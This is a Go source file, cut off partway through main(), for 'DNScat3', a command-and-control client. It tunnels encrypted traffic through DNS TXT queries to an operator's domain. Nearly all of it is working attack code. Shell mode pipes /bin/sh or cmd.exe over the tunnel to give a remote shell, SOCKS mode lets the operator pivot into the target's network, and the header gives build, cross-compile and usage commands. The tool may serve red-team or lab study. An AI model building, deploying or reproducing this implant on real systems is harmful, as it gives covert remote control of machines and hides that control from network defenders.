// DNScat3 Go client — single binary, no runtime dependencies.
//
// Domain requirement: ≤ 10 characters (e.g. 1337.codes, t.nl, c2.io).
//
// Implements the full DNScat3 protocol:
//   - Ephemeral X25519 ECDH key exchange
//   - ChaCha20-Poly1305 AEAD (nonce = seq(4LE) || channel(2LE) || 0x00×6)
//   - Sliding window (WINDOW_SIZE=128), 64 parallel goroutine pump workers
//   - EDNS0 advertised on every query (4096-byte UDP payload)
//   - 4 upstream labels × 30 bytes = 120 bytes CT → 104 bytes plaintext per query
//   - zlib compression (upstream); zlib decompression (downstream)
//   - Shell mode: pipes /bin/sh (or cmd.exe) over channel 0
//   - SOCKS5 mode: local SOCKS5 proxy; direct TCP from the target machine
//     (server-side tunnelled SOCKS5 requires the Python client)
//
// Build:
//   go mod tidy && go build -ldflags="-s -w" -o dnscat3 .
//
// Cross-compile:
//   GOOS=windows GOARCH=amd64  go build -ldflags="-s -w" -o dnscat3.exe .
//   GOOS=linux   GOARCH=arm64  go build -ldflags="-s -w" -o dnscat3-arm64 .
//   GOOS=darwin  GOARCH=arm64  go build -ldflags="-s -w" -o dnscat3-mac-arm64 .
//
// Usage:
//   ./dnscat3 --domain 1337.codes --dns 10.10.14.1
//   ./dnscat3 --domain 1337.codes --dns 10.10.14.1 --mode socks --socks-port 1080
package main

import (
	"bytes"
	"compress/zlib"
	"crypto/ecdh"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base32"
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"log"
	"net"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/crypto/chacha20poly1305"
	"golang.org/x/crypto/hkdf"
)

// ── Protocol constants ────────────────────────────────────────────────────────

const (
	T_HELLO    = 0x0
	T_HELLOR   = 0x1
	T_DATA     = 0x2
	T_ACK      = 0x3
	T_FIN      = 0x4
	T_OPEN     = 0x5
	T_CLOSE    = 0x6
	T_OPEN_ACK = 0x7

	WINDOW_SIZE    = 128
	CONCURRENT     = 64
	MAX_UP_CT      = 120 // 4 labels × 30 bytes
	MAX_UP_PAYLOAD = 104 // MAX_UP_CT - 16 (Poly1305 tag)
	DN_HDR_SIZE    = 9
	MAX_RETRIES    = 5
	RETRY_MS       = 2000
	EDNS0_UDP      = 4096

	ATYP_IPV4   = 0x01
	ATYP_DOMAIN = 0x03
	ATYP_IPV6   = 0x04
)

var b32Enc = base32.StdEncoding.WithPadding(base32.NoPadding)

// ── Crypto ────────────────────────────────────────────────────────────────────

type cipher struct{ key [32]byte }

func newCipher(key []byte) *cipher {
	c := &cipher{}
	copy(c.key[:], key)
	return c
}

func (c *cipher) nonce(seq, channel uint16) []byte {
	n := make([]byte, 12)
	binary.LittleEndian.PutUint32(n[0:4], uint32(seq))
	binary.LittleEndian.PutUint16(n[4:6], channel)
	return n
}

func (c *cipher) encrypt(seq, channel uint16, plain []byte) ([]byte, error) {
	aead, err := chacha20poly1305.New(c.key[:])
	if err != nil {
		return nil, err
	}
	return aead.Seal(nil, c.nonce(seq, channel), plain, nil), nil
}

func (c *cipher) decrypt(seq, channel uint16, ct []byte) ([]byte, error) {
	aead, err := chacha20poly1305.New(c.key[:])
	if err != nil {
		return nil, err
	}
	return aead.Open(nil, c.nonce(seq, channel), ct, nil)
}

func deriveKey(priv *ecdh.PrivateKey, peerPub []byte) ([]byte, error) {
	peer, err := ecdh.X25519().NewPublicKey(peerPub)
	if err != nil {
		return nil, err
	}
	shared, err := priv.ECDH(peer)
	if err != nil {
		return nil, err
	}
	h := hkdf.New(sha256.New, shared, nil, []byte("dnscat3-v1"))
	key := make([]byte, 32)
	_, err = io.ReadFull(h, key)
	return key, err
}

// ── Upstream encoding ─────────────────────────────────────────────────────────

func b32EncBytes(data []byte) string {
	return strings.ToLower(b32Enc.EncodeToString(data))
}

func b32DecStr(s string) ([]byte, error) {
	return b32Enc.DecodeString(strings.ToUpper(s))
}

// encodeUpstream returns the subdomain labels for one upstream packet.
// Caller appends "." + domain to form the FQDN.
// Always uses 4 labels (domain must be ≤ 10 chars, enforced at startup).
func encodeUpstream(ptype int, sid []byte, seq, channel uint16, payload []byte) string {
	hdr := fmt.Sprintf("%01x%x%04x%04x", ptype, sid, seq, channel)
	labels := []string{hdr}
	for i := 0; i < 4; i++ {
		lo, hi := i*30, (i+1)*30
		if lo >= len(payload) {
			break
		}
		if hi > len(payload) {
			hi = len(payload)
		}
		enc := b32EncBytes(payload[lo:hi])
		if len(enc) > 48 {
			enc = enc[:48]
		}
		labels = append(labels, enc)
	}
	return strings.Join(labels, ".")
}

// ── Compression ───────────────────────────────────────────────────────────────

func compressData(data []byte) []byte {
	var buf bytes.Buffer
	w, _ := zlib.NewWriterLevel(&buf, zlib.BestSpeed)
	w.Write(data)
	w.Close()
	if buf.Len() < len(data) {
		return buf.Bytes()
	}
	return data
}

func decompressData(data []byte) []byte {
	if len(data) < 2 {
		return data
	}
	r, err := zlib.NewReader(bytes.NewReader(data))
	if err != nil {
		return data
	}
	defer r.Close()
	out, err := io.ReadAll(r)
	if err != nil {
		return data
	}
	return out
}

// ── Downstream decoding ───────────────────────────────────────────────────────

type dnPacket struct {
	ptype   int
	session []byte
	dnSeq   uint16
	channel uint16
	payload []byte
}

func decodeDownstream(raw []byte) (*dnPacket, error) {
	if len(raw) < DN_HDR_SIZE {
		return nil, fmt.Errorf("packet too short: %d bytes", len(raw))
	}
	return &dnPacket{
		ptype:   int(raw[0]),
		session: raw[1:5],
		dnSeq:   binary.BigEndian.Uint16(raw[5:7]),
		channel: binary.BigEndian.Uint16(raw[7:9]),
		payload: raw[9:],
	}, nil
}

// ── DNS wire format ───────────────────────────────────────────────────────────

// buildQuery constructs a minimal DNS TXT query with EDNS0 OPT record.
func buildQuery(id uint16, qname string) []byte {
	buf := make([]byte, 0, 512)

	// 12-byte DNS header
	hdr := [12]byte{}
	binary.BigEndian.PutUint16(hdr[0:2], id)
	hdr[2] = 0x01 // RD=1
	binary.BigEndian.PutUint16(hdr[4:6], 1)   // QDCOUNT=1
	binary.BigEndian.PutUint16(hdr[10:12], 1) // ARCOUNT=1 (EDNS0)
	buf = append(buf, hdr[:]...)

	// Question section
	for _, label := range strings.Split(strings.TrimRight(qname, "."), ".") {
		buf = append(buf, byte(len(label)))
		buf = append(buf, label...)
	}
	buf = append(buf, 0x00)       // root
	buf = append(buf, 0x00, 0x10) // QTYPE=TXT
	buf = append(buf, 0x00, 0x01) // QCLASS=IN

	// EDNS0 OPT record: name=root(1B), type=41(2B), class=udpSize(2B), ttl=0(4B), rdlen=0(2B)
	buf = append(buf, 0x00)                    // root label
	buf = append(buf, 0x00, 0x29)              // TYPE=OPT(41)
	buf = append(buf, 0x10, 0x00)              // CLASS=4096 (UDP payload size)
	buf = append(buf, 0x00, 0x00, 0x00, 0x00) // TTL=0
	buf = append(buf, 0x00, 0x00)             // RDLENGTH=0
	return buf
}

// parseTXTResponse extracts and concatenates all TXT RDATA strings.
func parseTXTResponse(data []byte) []byte {
	if len(data) < 12 {
		return nil
	}
	ancount := int(binary.BigEndian.Uint16(data[6:8]))
	if ancount == 0 {
		return nil
	}

	off := 12
	off = skipName(data, off) // skip question name
	if off < 0 || off+4 > len(data) {
		return nil
	}
	off += 4 // QTYPE + QCLASS

	var out []byte
	for i := 0; i < ancount && off < len(data); i++ {
		off = skipName(data, off)
		if off < 0 || off+10 > len(data) {
			break
		}
		rtype := binary.BigEndian.Uint16(data[off : off+2])
		off += 8 // type(2)+class(2)+ttl(4)
		rdlen := int(binary.BigEndian.Uint16(data[off : off+2]))
		off += 2
		if off+rdlen > len(data) {
			break
		}
		rdata := data[off : off+rdlen]
		off += rdlen
		if rtype == 16 { // TXT
			for j := 0; j < len(rdata); {
				slen := int(rdata[j])
				j++
				if j+slen > len(rdata) {
					break
				}
				out = append(out, rdata[j:j+slen]...)
				j += slen
			}
		}
	}
	return out
}

func skipName(data []byte, off int) int {
	for off < len(data) {
		l := int(data[off])
		if l == 0 {
			return off + 1
		}
		if l&0xC0 == 0xC0 {
			return off + 2
		}
		off += 1 + l
	}
	return -1
}

// ── Async DNS transport ───────────────────────────────────────────────────────

type pendingQ struct {
	ch chan []byte
}

type dnsTransport struct {
	conn    *net.UDPConn
	mu      sync.Mutex
	pending map[uint16]*pendingQ
	nextID  uint32
}

func newDNSTransport(server string, port int) (*dnsTransport, error) {
	addr, err := net.ResolveUDPAddr("udp", fmt.Sprintf("%s:%d", server, port))
	if err != nil {
		return nil, err
	}
	conn, err := net.DialUDP("udp", nil, addr)
	if err != nil {
		return nil, err
	}
	conn.SetReadBuffer(1 << 20)
	conn.SetWriteBuffer(1 << 20)
	t := &dnsTransport{conn: conn, pending: make(map[uint16]*pendingQ)}
	go t.readLoop()
	return t, nil
}

func (t *dnsTransport) readLoop() {
	buf := make([]byte, 65535)
	for {
		n, err := t.conn.Read(buf)
		if err != nil {
			return
		}
		if n < 2 {
			continue
		}
		id := binary.BigEndian.Uint16(buf[0:2])
		resp := make([]byte, n)
		copy(resp, buf[:n])
		t.mu.Lock()
		pq := t.pending[id]
		if pq != nil {
			delete(t.pending, id)
		}
		t.mu.Unlock()
		if pq != nil {
			select {
			case pq.ch <- resp:
			default:
			}
		}
	}
}

func (t *dnsTransport) query(qname string, timeout time.Duration) []byte {
	id := uint16(atomic.AddUint32(&t.nextID, 1))
	pkt := buildQuery(id, qname)
	ch := make(chan []byte, 1)
	pq := &pendingQ{ch: ch}
	t.mu.Lock()
	t.pending[id] = pq
	t.mu.Unlock()
	if _, err := t.conn.Write(pkt); err != nil {
		t.mu.Lock()
		delete(t.pending, id)
		t.mu.Unlock()
		return nil
	}
	select {
	case resp := <-ch:
		return resp
	case <-time.After(timeout):
		t.mu.Lock()
		delete(t.pending, id)
		t.mu.Unlock()
		return nil
	}
}

// ── Window entry ──────────────────────────────────────────────────────────────

type winEntry struct {
	ptype   int
	chID    uint16
	ct      []byte
	ts      time.Time
	retries int
}

// winKey packs (chID, seq) into a uint32 for upWindow map keys.
func winKey(chID, seq uint16) uint32 {
	return uint32(chID)<<16 | uint32(seq)
}

// ── Send item ─────────────────────────────────────────────────────────────────

type sendItem struct {
	ptype int
	chID  uint16
	seq   uint16
	ct    []byte
}

// ── Downstream data entry ─────────────────────────────────────────────────────

type dnEntry struct {
	ch   uint16
	data []byte
}

// ── Per-SOCKS-channel state ───────────────────────────────────────────────────

type goChannel struct {
	id      uint16
	recvQ   chan []byte
	openAck chan uint8
	upSeq   uint16
	upSeqMu sync.Mutex
	closed  int32 // atomic bool
}

func (ch *goChannel) isClosed() bool { return atomic.LoadInt32(&ch.closed) != 0 }
func (ch *goChannel) close()         { atomic.StoreInt32(&ch.closed, 1) }

// ── Stats ─────────────────────────────────────────────────────────────────────

type stats struct {
	bytesUp uint64
	bytesDn uint64
}

// ── Client ────────────────────────────────────────────────────────────────────

type client struct {
	domain string
	dns    *dnsTransport
	sid    []byte
	ciph   *cipher

	// Session-level upstream window (composite key: winKey(chID, seq))
	upWindow sync.Map // uint32 -> *winEntry

	// Channel 0 (shell) upstream sequence
	upSeqMu sync.Mutex
	upSeq   uint16

	// Session-level downstream ordering
	dnNextMu sync.Mutex
	dnNext   uint16
	dnBuf    sync.Map // uint32 dn_seq -> dnEntry

	sendQ   chan sendItem
	outData chan []byte // channel 0 (shell) downstream data

	// SOCKS channels (channel 1-N)
	channels sync.Map // uint16 chID -> *goChannel
	nextChID uint32   // atomic; start at 1

	running int32 // atomic
	st      stats
}

func newClient(domain, dnsServer string, dnsPort int) (*client, error) {
	t, err := newDNSTransport(dnsServer, dnsPort)
	if err != nil {
		return nil, err
	}
	sid := make([]byte, 4)
	rand.Read(sid)
	return &client{
		domain:   strings.TrimRight(domain, "."),
		dns:      t,
		sid:      sid,
		sendQ:    make(chan sendItem, WINDOW_SIZE*4),
		outData:  make(chan []byte, 512),
		nextChID: 0, // first alloc returns 1
	}, nil
}

func (c *client) isRunning() bool       { return atomic.LoadInt32(&c.running) == 1 }
func (c *client) stop()                 { atomic.StoreInt32(&c.running, 0) }
func (c *client) qname(sub string) string { return sub + "." + c.domain }

// ── Handshake ─────────────────────────────────────────────────────────────────

func (c *client) handshake() error {
	priv, err := ecdh.X25519().GenerateKey(rand.Reader)
	if err != nil {
		return err
	}
	pub := priv.PublicKey().Bytes()

	labels := encodeUpstream(T_HELLO, c.sid, 0, 0, pub)
	qn     := c.qname(labels)
	delay  := 500 * time.Millisecond

	for attempt := 0; attempt < MAX_RETRIES; attempt++ {
		resp := c.dns.query(qn, 5*time.Second)
		if resp != nil {
			txt := parseTXTResponse(resp)
			if txt != nil {
				pkt, err := decodeDownstream(txt)
				if err == nil && pkt.ptype == T_HELLOR && len(pkt.payload) >= 32 {
					key, err := deriveKey(priv, pkt.payload[:32])
					if err == nil {
						c.ciph = newCipher(key)
						return nil
					}
				}
			}
		}
		log.Printf("handshake attempt %d/%d failed, retry in %v", attempt+1, MAX_RETRIES, delay)
		time.Sleep(delay)
		if delay < 8*time.Second {
			delay *= 2
		}
	}
	return fmt.Errorf("handshake failed after %d attempts", MAX_RETRIES)
}

// ── Upstream send ─────────────────────────────────────────────────────────────

// enqueue slices data into chunks, encrypts each, adds to window and sendQ (channel 0 / shell).
func (c *client) enqueue(data []byte) {
	for i := 0; i < len(data); i += MAX_UP_PAYLOAD {
		end := i + MAX_UP_PAYLOAD
		if end > len(data) {
			end = len(data)
		}
		chunk := compressData(data[i:end])
		c.upSeqMu.Lock()
		seq := c.upSeq
		c.upSeq++
		c.upSeqMu.Unlock()

		ct, err := c.ciph.encrypt(seq, 0, chunk)
		if err != nil {
			continue
		}
		c.upWindow.Store(winKey(0, seq), &winEntry{ptype: T_DATA, chID: 0, ct: ct, ts: time.Now()})
		select {
		case c.sendQ <- sendItem{ptype: T_DATA, chID: 0, seq: seq, ct: ct}:
		default:
		}
		atomic.AddUint64(&c.st.bytesUp, uint64(len(chunk)))
	}
}

// ── Pump workers ──────────────────────────────────────────────────────────────

func (c *client) pumpWorker(wg *sync.WaitGroup) {
	defer wg.Done()
	for c.isRunning() {
		var item sendItem
		select {
		case item = <-c.sendQ:
		case <-time.After(200 * time.Millisecond):
			// ACK poll — send dn_next so server knows what to send downstream
			ack := make([]byte, 2)
			c.dnNextMu.Lock()
			binary.BigEndian.PutUint16(ack, c.dnNext)
			c.dnNextMu.Unlock()
			labels := encodeUpstream(T_ACK, c.sid, 0, 0, ack)
			if resp := c.dns.query(c.qname(labels), 3*time.Second); resp != nil {
				c.handleResponse(resp)
			}
			continue
		}
		labels := encodeUpstream(item.ptype, c.sid, item.seq, item.chID, item.ct)
		if resp := c.dns.query(c.qname(labels), 3*time.Second); resp != nil {
			c.handleResponse(resp)
		}
	}
}

// ── Response handling ─────────────────────────────────────────────────────────

func (c *client) handleResponse(raw []byte) {
	txt := parseTXTResponse(raw)
	if txt == nil {
		return
	}
	pkt, err := decodeDownstream(txt)
	if err != nil {
		return
	}
	if string(pkt.session) != string(c.sid) {
		return
	}

	switch pkt.ptype {
	case T_FIN:
		log.Println("server sent FIN — closing")
		c.stop()

	case T_ACK:
		if len(pkt.payload) >= 2 {
			acked := binary.BigEndian.Uint16(pkt.payload[:2])
			c.slideWindow(acked)
		}

	case T_DATA:
		plain, err := c.ciph.decrypt(pkt.dnSeq, pkt.channel, pkt.payload)
		if err != nil {
			return
		}
		plain = decompressData(plain)
		atomic.AddUint64(&c.st.bytesDn, uint64(len(plain)))

		// Buffer for in-order session-level delivery
		c.dnBuf.Store(uint32(pkt.dnSeq), dnEntry{ch: pkt.channel, data: plain})
		c.dnNextMu.Lock()
		for {
			v, ok := c.dnBuf.LoadAndDelete(uint32(c.dnNext))
			if !ok {
				break
			}
			e := v.(dnEntry)
			c.dnNext = (c.dnNext + 1) & 0xFFFF
			if e.ch == 0 {
				select {
				case c.outData <- e.data:
				default:
				}
			} else if chv, ok2 := c.channels.Load(e.ch); ok2 {
				goCh := chv.(*goChannel)
				if !goCh.isClosed() {
					select {
					case goCh.recvQ <- e.data:
					default:
					}
				}
			}
		}
		c.dnNextMu.Unlock()

	case T_OPEN_ACK:
		// Server completed (or failed) a T_OPEN we sent — notify the waiting socksConn
		plain, err := c.ciph.decrypt(pkt.dnSeq, pkt.channel, pkt.payload)
		if err == nil && len(plain) >= 1 {
			if chv, ok := c.channels.Load(pkt.channel); ok {
				goCh := chv.(*goChannel)
				select {
				case goCh.openAck <- plain[0]:
				default:
				}
			}
		}
		// Remove the T_OPEN from the retransmit window
		c.upWindow.Delete(winKey(pkt.channel, 0))
		// Advance downstream ordering
		c.advanceDnNext(pkt.dnSeq)

	case T_CLOSE:
		// Server closed a channel (e.g. remote TCP disconnected)
		if chv, ok := c.channels.Load(pkt.channel); ok {
			chv.(*goChannel).close()
		}
		c.advanceDnNext(pkt.dnSeq)

	case T_OPEN:
		// Server-side SOCKS: server asks client to connect to a target.
		// Decrypt T_OPEN payload, connect locally, send T_OPEN_ACK upstream.
		if len(pkt.payload) > 0 {
			plain, err := c.ciph.decrypt(pkt.dnSeq, pkt.channel, pkt.payload)
			if err == nil {
				go c.handleServerOpen(pkt.channel, plain)
			}
		}
		c.advanceDnNext(pkt.dnSeq)
	}
}

// advanceDnNext advances the downstream ordering counter for control packets
// (T_OPEN_ACK, T_CLOSE, T_OPEN) that consume a dn_seq slot but aren't T_DATA.
func (c *client) advanceDnNext(dnSeq uint16) {
	c.dnNextMu.Lock()
	defer c.dnNextMu.Unlock()
	if dnSeq == c.dnNext {
		c.dnNext = (c.dnNext + 1) & 0xFFFF
		// Drain any buffered T_DATA that were waiting behind this slot
		for {
			v, ok := c.dnBuf.LoadAndDelete(uint32(c.dnNext))
			if !ok {
				break
			}
			e := v.(dnEntry)
			c.dnNext = (c.dnNext + 1) & 0xFFFF
			if e.ch == 0 {
				select {
				case c.outData <- e.data:
				default:
				}
			} else if chv, ok2 := c.channels.Load(e.ch); ok2 {
				goCh := chv.(*goChannel)
				if !goCh.isClosed() {
					select {
					case goCh.recvQ <- e.data:
					default:
					}
				}
			}
		}
	}
}

func (c *client) slideWindow(ackedNext uint16) {
	c.upWindow.Range(func(k, v interface{}) bool {
		seq := uint16(k.(uint32)) // lower 16 bits are the seq
		if (ackedNext-seq-1)&0xFFFF < WINDOW_SIZE {
			c.upWindow.Delete(k)
		}
		return true
	})
}

// ── Retransmit ────────────────────────────────────────────────────────────────

func (c *client) retransmitLoop() {
	for c.isRunning() {
		time.Sleep(500 * time.Millisecond)
		now := time.Now()
		c.upWindow.Range(func(k, v interface{}) bool {
			key   := k.(uint32)
			chID  := uint16(key >> 16)
			seq   := uint16(key)
			entry := v.(*winEntry)
			if now.Sub(entry.ts) > RETRY_MS*time.Millisecond {
				if entry.retries >= MAX_RETRIES {
					c.upWindow.Delete(key)
				} else {
					entry.retries++
					entry.ts = now
					select {
					case c.sendQ <- sendItem{ptype: entry.ptype, chID: chID, seq: seq, ct: entry.ct}:
					default:
					}
				}
			}
			return true
		})
	}
}

// ── Stats display ─────────────────────────────────────────────────────────────

func (c *client) statsLoop() {
	prev   := time.Now()
	prevUp := uint64(0)
	prevDn := uint64(0)
	for c.isRunning() {
		time.Sleep(5 * time.Second)
		now := time.Now()
		dt  := now.Sub(prev).Seconds()
		up  := atomic.LoadUint64(&c.st.bytesUp)
		dn  := atomic.LoadUint64(&c.st.bytesDn)
		fmt.Fprintf(os.Stderr,
			"[stats] ↑%.1f KB/s  ↓%.1f KB/s  total ↑%dKB ↓%dKB\n",
			float64(up-prevUp)/1024/dt,
			float64(dn-prevDn)/1024/dt,
			up/1024, dn/1024)
		prev   = now
		prevUp = up
		prevDn = dn
	}
}

// ── Shell mode ────────────────────────────────────────────────────────────────

func (c *client) runShell() error {
	var shell string
	if runtime.GOOS == "windows" {
		shell = "cmd.exe"
	} else {
		shell = "/bin/sh"
	}

	cmd    := exec.Command(shell)
	stdin, err  := cmd.StdinPipe();  if err != nil { return err }
	stdout, err := cmd.StdoutPipe(); if err != nil { return err }
	stderr, err := cmd.StderrPipe(); if err != nil { return err }
	if err := cmd.Start(); err != nil {
		return err
	}

	readPipe := func(r io.Reader) {
		buf := make([]byte, MAX_UP_PAYLOAD*8)
		for {
			n, err := r.Read(buf)
			if n > 0 {
				c.enqueue(buf[:n])
			}
			if err != nil {
				break
			}
		}
	}
	go readPipe(stdout)
	go readPipe(stderr)

	go func() {
		for data := range c.outData {
			if _, err := stdin.Write(data); err != nil {
				break
			}
		}
	}()

	atomic.StoreInt32(&c.running, 1)
	var wg sync.WaitGroup
	for i := 0; i < CONCURRENT; i++ {
		wg.Add(1)
		go c.pumpWorker(&wg)
	}
	go c.retransmitLoop()
	go c.statsLoop()

	cmd.Wait()
	c.stop()
	wg.Wait()
	close(c.outData)
	return nil
}

// ── SOCKS5 mode ───────────────────────────────────────────────────────────────
// The Go client creates a local SOCKS5 listener. Each connection sends T_OPEN
// upstream; the server makes the actual TCP connection and sends T_OPEN_ACK.
// Data flows: local app → Go client → T_DATA upstream → server → remote TCP
//             remote TCP → server → T_DATA downstream → Go client → local app

func (c *client) runSocks(port int) error {
	ln, err := net.Listen("tcp", fmt.Sprintf("127.0.0.1:%d", port))
	if err != nil {
		return err
	}
	log.Printf("SOCKS5 listening on 127.0.0.1:%d", port)

	atomic.StoreInt32(&c.running, 1)
	var wg sync.WaitGroup
	for i := 0; i < CONCURRENT; i++ {
		wg.Add(1)
		go c.pumpWorker(&wg)
	}
	go c.retransmitLoop()
	go c.statsLoop()

	go func() {
		for c.isRunning() {
			conn, err := ln.Accept()
			if err != nil {
				break
			}
			go c.socksConn(conn)
		}
		c.stop()
		wg.Wait()
	}()

	// Block until done
	for c.isRunning() {
		time.Sleep(500 * time.Millisecond)
	}
	ln.Close()
	return nil
}

func (c *client) socksConn(conn net.Conn) {
	defer conn.Close()
	buf := make([]byte, 512)

	// Auth negotiation
	if _, err := io.ReadFull(conn, buf[:2]); err != nil {
		return
	}
	if buf[0] != 0x05 {
		return
	}
	if _, err := io.ReadFull(conn, buf[:buf[1]]); err != nil {
		return
	}
	conn.Write([]byte{0x05, 0x00})

	// CONNECT request
	if _, err := io.ReadFull(conn, buf[:4]); err != nil {
		return
	}
	if buf[1] != 0x01 {
		conn.Write([]byte{0x05, 0x07, 0x00, 0x01, 0, 0, 0, 0, 0, 0})
		return
	}
	atyp := buf[3]

	// Build T_OPEN payload: ATYP(1) + addr + port(2)
	var openPl []byte
	switch atyp {
	case ATYP_IPV4:
		ab := make([]byte, 4)
		if _, err := io.ReadFull(conn, ab); err != nil {
			return
		}
		portB := make([]byte, 2)
		if _, err := io.ReadFull(conn, portB); err != nil {
			return
		}
		openPl = append([]byte{ATYP_IPV4}, ab...)
		openPl = append(openPl, portB...)
	case ATYP_DOMAIN:
		n := make([]byte, 1)
		if _, err := io.ReadFull(conn, n); err != nil {
			return
		}
		ab := make([]byte, int(n[0]))
		if _, err := io.ReadFull(conn, ab); err != nil {
			return
		}
		portB := make([]byte, 2)
		if _, err := io.ReadFull(conn, portB); err != nil {
			return
		}
		openPl = append([]byte{ATYP_DOMAIN, n[0]}, ab...)
		openPl = append(openPl, portB...)
	case ATYP_IPV6:
		ab := make([]byte, 16)
		if _, err := io.ReadFull(conn, ab); err != nil {
			return
		}
		portB := make([]byte, 2)
		if _, err := io.ReadFull(conn, portB); err != nil {
			return
		}
		openPl = append([]byte{ATYP_IPV6}, ab...)
		openPl = append(openPl, portB...)
	default:
		conn.Write([]byte{0x05, 0x08, 0x00, 0x01, 0, 0, 0, 0, 0, 0})
		return
	}

	// Allocate a channel for this SOCKS connection
	chID := uint16(atomic.AddUint32(&c.nextChID, 1))
	goCh := &goChannel{
		id:      chID,
		recvQ:   make(chan []byte, 512),
		openAck: make(chan uint8, 1),
	}
	c.channels.Store(chID, goCh)
	defer func() {
		goCh.close()
		c.channels.Delete(chID)
	}()

	// Encrypt T_OPEN payload and enqueue (seq 0 for this channel's first packet)
	ct, err := c.ciph.encrypt(goCh.upSeq, chID, openPl)
	if err != nil {
		return
	}
	seq := goCh.upSeq
	goCh.upSeq++
	c.upWindow.Store(winKey(chID, seq), &winEntry{ptype: T_OPEN, chID: chID, ct: ct, ts: time.Now()})
	select {
	case c.sendQ <- sendItem{ptype: T_OPEN, chID: chID, seq: seq, ct: ct}:
	default:
		return
	}

	// Wait for server to connect and send T_OPEN_ACK
	select {
	case status := <-goCh.openAck:
		if status != 0 {
			conn.Write([]byte{0x05, 0x05, 0x00, 0x01, 0, 0, 0, 0, 0, 0})
			return
		}
	case <-time.After(15 * time.Second):
		conn.Write([]byte{0x05, 0x05, 0x00, 0x01, 0, 0, 0, 0, 0, 0})
		return
	}

	conn.Write([]byte{0x05, 0x00, 0x00, 0x01, 0, 0, 0, 0, 0, 0})

	done := make(chan struct{}, 2)

	// local app → DNS tunnel (T_DATA upstream)
	go func() {
		readBuf := make([]byte, MAX_UP_PAYLOAD)
		for !goCh.isClosed() {
			n, err := conn.Read(readBuf)
			if n > 0 {
				chunk := compressData(readBuf[:n])
				goCh.upSeqMu.Lock()
				s := goCh.upSeq
				goCh.upSeq++
				goCh.upSeqMu.Unlock()
				ct2, err2 := c.ciph.encrypt(s, chID, chunk)
				if err2 == nil {
					c.upWindow.Store(winKey(chID, s), &winEntry{ptype: T_DATA, chID: chID, ct: ct2, ts: time.Now()})
					select {
					case c.sendQ <- sendItem{ptype: T_DATA, chID: chID, seq: s, ct: ct2}:
					default:
					}
					atomic.AddUint64(&c.st.bytesUp, uint64(n))
				}
			}
			if err != nil {
				break
			}
		}
		done <- struct{}{}
	}()

	// DNS tunnel → local app (data arrives via goCh.recvQ from handleResponse)
	go func() {
		for !goCh.isClosed() {
			select {
			case data := <-goCh.recvQ:
				if _, err := conn.Write(data); err != nil {
					done <- struct{}{}
					return
				}
			case <-time.After(30 * time.Second):
				done <- struct{}{}
				return
			}
		}
		done <- struct{}{}
	}()

	<-done
	goCh.close()
}

// handleServerOpen is called when the server sends T_OPEN downstream (server-side
// SOCKS: operator connects to the server's SOCKS5 port and asks this client to
// reach a local network host). We connect to the target locally and send T_OPEN_ACK.
func (c *client) handleServerOpen(chID uint16, payload []byte) {
	if len(payload) < 1 {
		return
	}
	atyp := payload[0]
	var addr string
	var port uint16
	switch atyp {
	case ATYP_IPV4:
		if len(payload) < 7 {
			return
		}
		addr = net.IP(payload[1:5]).String()
		port = binary.BigEndian.Uint16(payload[5:7])
	case ATYP_DOMAIN:
		if len(payload) < 2 {
			return
		}
		n := int(payload[1])
		if len(payload) < 4+n {
			return
		}
		addr = string(payload[2 : 2+n])
		port = binary.BigEndian.Uint16(payload[2+n : 4+n])
	case ATYP_IPV6:
		if len(payload) < 19 {
			return
		}
		addr = net.IP(payload[1:17]).String()
		port = binary.BigEndian.Uint16(payload[17:19])
	default:
		return
	}

	// Create a channel for this server-opened connection
	goCh := &goChannel{
		id:      chID,
		recvQ:   make(chan []byte, 512),
		openAck: make(chan uint8, 1),
	}
	c.channels.Store(chID, goCh)

	status := uint8(0)
	var remote net.Conn
	var connErr error
	remote, connErr = net.DialTimeout("tcp", fmt.Sprintf("%s:%d", addr, port), 10*time.Second)
	if connErr != nil {
		log.Printf("server-open ch=%d connect %s:%d failed: %v", chID, addr, port, connErr)
		status = 2
	}

	// Send T_OPEN_ACK upstream
	ackPl, err := c.ciph.encrypt(goCh.upSeq, chID, []byte{status})
	if err == nil {
		goCh.upSeqMu.Lock()
		s := goCh.upSeq
		goCh.upSeq++
		goCh.upSeqMu.Unlock()
		c.upWindow.Store(winKey(chID, s), &winEntry{ptype: T_OPEN_ACK, chID: chID, ct: ackPl, ts: time.Now()})
		select {
		case c.sendQ <- sendItem{ptype: T_OPEN_ACK, chID: chID, seq: s, ct: ackPl}:
		default:
		}
	}

	if status != 0 || remote == nil {
		goCh.close()
		c.channels.Delete(chID)
		return
	}

	done := make(chan struct{}, 2)

	// remote → tunnel (T_DATA upstream)
	go func() {
		readBuf := make([]byte, MAX_UP_PAYLOAD)
		for !goCh.isClosed() {
			n, err := remote.Read(readBuf)
			if n > 0 {
				chunk := compressData(readBuf[:n])
				goCh.upSeqMu.Lock()
				s := goCh.upSeq
				goCh.upSeq++
				goCh.upSeqMu.Unlock()
				ct2, err2 := c.ciph.encrypt(s, chID, chunk)
				if err2 == nil {
					c.upWindow.Store(winKey(chID, s), &winEntry{ptype: T_DATA, chID: chID, ct: ct2, ts: time.Now()})
					select {
					case c.sendQ <- sendItem{ptype: T_DATA, chID: chID, seq: s, ct: ct2}:
					default:
					}
				}
			}
			if err != nil {
				break
			}
		}
		done <- struct{}{}
	}()

	// tunnel → remote (T_DATA downstream from recvQ)
	go func() {
		for !goCh.isClosed() {
			select {
			case data := <-goCh.recvQ:
				if _, err := remote.Write(data); err != nil {
					done <- struct{}{}
					return
				}
			case <-time.After(30 * time.Second):
				done <- struct{}{}
				return
			}
		}
		done <- struct{}{}
	}()

	<-done
	goCh.close()
	remote.Close()
	c.channels.Delete(chID)
}

// ── Main ──────────────────────────────────────────────────────────────────────

func main() {
	domain    := flag.String("domain", "", "DNS tunnel domain (required)")
	dnsServer := flag.String("dns", "8.8.8.8", "DNS server IP — use C2 IP for full EDNS0 speed")
	dnsPort   := flag.Int("port", 53, "DNS server port")
	mode      := flag.String("mode", "shell", "Tunnel mode: shell | socks")
	socksPort := flag.Int("socks-port", 1080, "Local SOCKS5 port (socks mode)")
	flag.Parse()

	if *domain == "" {
		fmt.Fprintln(os.Stderr, "error: --domain is required")
		flag.Usage()
		os.Exit(1)
	}
	d := strings.TrimRight(*domain, ".")
	if len(d) > 10 {
